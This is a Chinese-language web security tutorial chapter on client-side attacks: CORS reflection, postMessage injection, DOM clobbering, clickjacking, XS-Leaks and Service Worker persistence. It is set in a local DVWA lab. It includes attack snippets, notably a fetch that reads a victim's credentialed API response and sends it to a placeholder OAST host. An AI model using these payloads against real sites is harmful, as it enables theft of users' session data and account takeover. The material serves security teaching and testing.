客户端侧攻击
========================================

本节导学
----------------------------------------
- 学完能做到：把"服务端看起来没漏洞"的站点，从浏览器一侧找出可被利用的点——跨域配置、跨窗口通信、跨站泄漏、点击劫持、前端持久化、供应链。
- 前置知识：同源策略与 CORS（见 ``xss/sop``）、CSP 与 Cookie 属性（见 ``xss/mitigation``）。
- 在真实工作中的位置：服务端的漏洞表现为"数据被非预期读取"，客户端侧的问题表现为"浏览器替攻击者完成了跨域操作"。后者常被评为中危，但组合起来能直接接管账号。

原理
----------------------------------------
浏览器是 Web 应用的信任边界。它替用户自动携带 Cookie、自动跟随重定向、自动执行页面里的脚本。
只要能让受害者的浏览器"按你的意图"发一次请求、读一次响应、嵌一次页面，你就不需要碰到服务端。

类比：浏览器是替你办手续的助理。你签过一次授权，助理就记住了；任何拿着你的名片来的人，助理都会照办。客户端侧攻击找的就是"助理会照办但你不希望它照办"的地方。

因果链：

1. 服务器信任"来自浏览器的请求"，而浏览器会自动带上凭据。
2. 服务端或前端把某个跨域限制配宽（CORS 反射 Origin、``postMessage`` 不校验来源）。
3. 攻击者页面因此能读到跨域响应，或向目标窗口注入消息。
4. 读到的数据被带外发送，注入的消息被目标页面当作内部指令执行。

一句话判据：客户端侧问题的价值，取决于"攻击者页面能否让目标浏览器替它读或写"。能读就是数据泄露，能写就是操作冒用。

分类与判断
----------------------------------------
按被破坏的机制分五类，判据是"哪条浏览器边界被绕开"：

- CORS 配置错误：绕开"跨源读"限制。判据是反射 ``Origin`` 且允许凭据。
- 跨窗口通信：绕开"窗口隔离"。判据是接收端不校验 ``event.origin``，或发送端用 ``targetOrigin: *``。
- DOM Clobbering：绕开"脚本逻辑"。判据是注入的 ``id``/``name`` 覆盖了脚本预期的全局变量。
- 跨站泄漏（XS-Leaks）：不读响应，靠侧信道推断状态。判据是页面可被嵌套且存在可观测差异。
- 点击劫持 / 前端持久化：绕开"用户意图"与"会话生命周期"。判据是没有 ``frame-ancestors``，或 Service Worker 可注册。

前置知识速查
----------------------------------------
CORS 的关键在于"允许凭据"这一项，缺了它跨域读只对公开接口有效：

::

    Access-Control-Allow-Origin: http://ATTACKER_HOST
    Access-Control-Allow-Credentials: true
    # 上面两条同时出现 = 任意站点可读登录态数据

``postMessage`` 的两端都可能出问题：

::

    // 危险：不校验来源，直接执行
    window.addEventListener("message", e => { eval(e.data); });

    // 相对安全：先校验来源，再按类型白名单处理
    window.addEventListener("message", e => {
      if (e.origin !== "https://app.example.com") return;
      if (e.data && e.data.type === "resize") { /* 白名单处理 */ }
    });

点击劫持与嵌套控制，两个头谁先谁后：

::

    Content-Security-Policy: frame-ancestors 'self'     # 优先
    X-Frame-Options: DENY                               # 兼容旧浏览器

环境准备
----------------------------------------
准备两个不同端口的本地站点，一个当"受害者"，一个当"攻击者页面"：

::

    docker run -d --name victim -p 8001:80 vulnerables/web-dvwa
    docker run -d --name attacker -p 8002:80 nginx:alpine
    # 8002 放攻击者 HTML；两个端口不同即不同源

分步实操
----------------------------------------
Step 1：测 CORS 是否反射 Origin
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：带一个外部 ``Origin`` 请求，看服务端是否照抄回来。

::

    curl -s -I -H "Origin: http://ATTACKER_HOST" http://TARGET/api/me | grep -i "access-control"
    应看到（危险）：Access-Control-Allow-Origin: http://ATTACKER_HOST
                     Access-Control-Allow-Credentials: true

怎么判读：两条同时出现即成立。再试 ``Origin: null``（沙箱 iframe、``data:`` 都能构造 null），以及子域变体。校验用 ``startsWith``/``endsWith`` 时，``example.com.attacker.net`` 与 ``evilexample.com`` 都能过。

Step 2：用攻击者页面读走数据
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：把刚才的结论落成一个最小利用页。

::

    <script>
    fetch("http://TARGET/api/me", {credentials: "include"})
      .then(r => r.text())
      .then(t => fetch("http://OAST_DOMAIN/collect?d=" + encodeURIComponent(t)));
    </script>
    应看到：OAST_DOMAIN 收到包含受害者资料的回连请求

怎么判读：只有"允许凭据"时这个页面才读得到数据。返回 CORS 错误说明放行不成立，回到 Step 1 确认头是否只对某些路径生效。

Step 3：postMessage 注入
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：在自己的页面里嵌目标 iframe，向它发消息，看是否被执行。

::

    <iframe src="http://TARGET/page" id="f"></iframe>
    <script>
    setTimeout(() => {
      document.getElementById("f").contentWindow.postMessage("<img src=x onerror=alert(1)>", "*");
    }, 2000);
    </script>
    应看到：目标页面里弹出 alert，或 DOM 中出现该 img 节点

怎么判读：先 hook 目标的 ``message`` 监听（在控制台重写 ``addEventListener``）观察消息格式，再按格式构造。判据是目标没有校验 ``event.origin``，或校验了但可以被 ``data:``、``about:blank``、同站子域绕过。

Step 4：DOM Clobbering
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：在允许注入 HTML 的位置，用 ``id``/``name`` 覆盖脚本预期的变量。

::

    <form id="config"><input name="apiBase" value="https://ATTACKER_HOST"></form>
    <img name="CONFIG_ENDPOINT" src="https://ATTACKER_HOST">
    <script>
      if (window.CONFIG_ENDPOINT) { fetch(window.CONFIG_ENDPOINT); }   // 取到了攻击者地址
    </script>
    应看到：请求发往 ATTACKER_HOST

怎么判读：判据是脚本用全局变量名直接访问配置，而不是 ``document.getElementById``。影响包括绕过前端校验、改写脚本加载地址、让第三方库取到错误 DOM 节点。

Step 5：点击劫持
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：用透明 iframe 覆盖诱导页，让点击落在目标的关键操作上。

::

    <style>iframe{opacity:0.01;position:absolute;top:0;left:0;width:100%;height:100%}</style>
    <iframe src="http://TARGET/settings"></iframe>
    <button style="position:absolute;top:40%;left:30%">领取奖励</button>
    应看到：用户点击"领取奖励"时实际点到了目标页的保存按钮

怎么判读：目标页面可被嵌套即成立。判据是响应头里既没有 ``frame-ancestors`` 也没有 ``X-Frame-Options``。拖拽劫持与双击劫持是同一思路的变体。

Step 6：XS-Leaks 与 Service Worker
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：确认侧信道可观测性，以及前端能否持久化。

::

    # 侧信道：靠 onload/onerror、frame 数量、缓存命中推断状态
    <iframe src="http://TARGET/private" onload="fetch('http://OAST_DOMAIN/hit')"></iframe>
    # 前端持久化：能否注册 Service Worker
    navigator.serviceWorker.register('/sw.js', {scope: '/'});
    应看到：OAST_DOMAIN 收到 hit（说明 iframe 可加载）；SW 注册成功后可拦截作用域内请求

怎么判读：XS-Leaks 单点危害有限，用于判断"是否登录""是否存在某条记录"时有价值。SW 一旦注册即形成持久化，检查 ``/sw.js`` 是否可控、作用域是否过宽。

验证与判读
----------------------------------------
成功判据：攻击者页面读到了跨域数据，或目标窗口执行了注入的消息，或点击被转嫁到关键操作，或侧信道能稳定区分两种状态。

失败时先查三件事：响应头是否真的放行（用 ``curl -I`` 看，不看浏览器缓存）；``SameSite`` 是否挡住了跨站携带（``Lax`` 会挡住跨站 POST）；页面是否被 ``frame-ancestors`` 或沙箱属性限制。

常见坑
----------------------------------------
- 只看 ``Access-Control-Allow-Origin: *`` 就下结论。没有 ``Allow-Credentials: true`` 时读不到登录态数据。
- 忽略 ``Vary: Origin``。缺失会让缓存把 A 站的放行结果返给 B 站，这类问题比反射更隐蔽。
- 在控制台里测 postMessage。必须在真实跨窗口场景里测，控制台环境会掩盖 origin 差异。
- 把 DOM Clobbering 当成 XSS。它不执行脚本，改变的是脚本逻辑，报告要写清影响。
- 忘了前端供应链。无 ``integrity`` 的 CDN 脚本与有完整 DOM 权限的客服 SDK，等同 XSS 能力。

练习
----------------------------------------
1. 用 ``curl -I`` 判断三个站点的 CORS 配置，各给一条结论与证据头。
2. 复现一次反射 ``Origin`` 且允许凭据的跨域读取，把带外收到的数据记录下来。
3. 写一个只响应特定 ``type`` 的 ``message`` 处理函数，并说明它挡住了哪些攻击。
4. 综合题：目标无 ``frame-ancestors``、``X-Frame-Options`` 缺失、敏感操作用 GET 触发、页面可被嵌套。设计一条点击劫持链，并说明为什么 GET 触发让危害更大。

小结
----------------------------------------
客户端侧问题都是"浏览器替攻击者读或写"；判类看被绕开的边界；验证先看响应头，再在真实跨窗口场景里复现。

参考链接
----------------------------------------
- `PortSwigger: CORS <https://portswigger.net/web-security/cors>`_
- `PortSwigger: Clickjacking <https://portswigger.net/web-security/clickjacking>`_
- `XS-Leaks Wiki <https://xsleaks.dev/>`_
- `MDN: postMessage <https://developer.mozilla.org/en-US/docs/Web/API/Window/postMessage>`_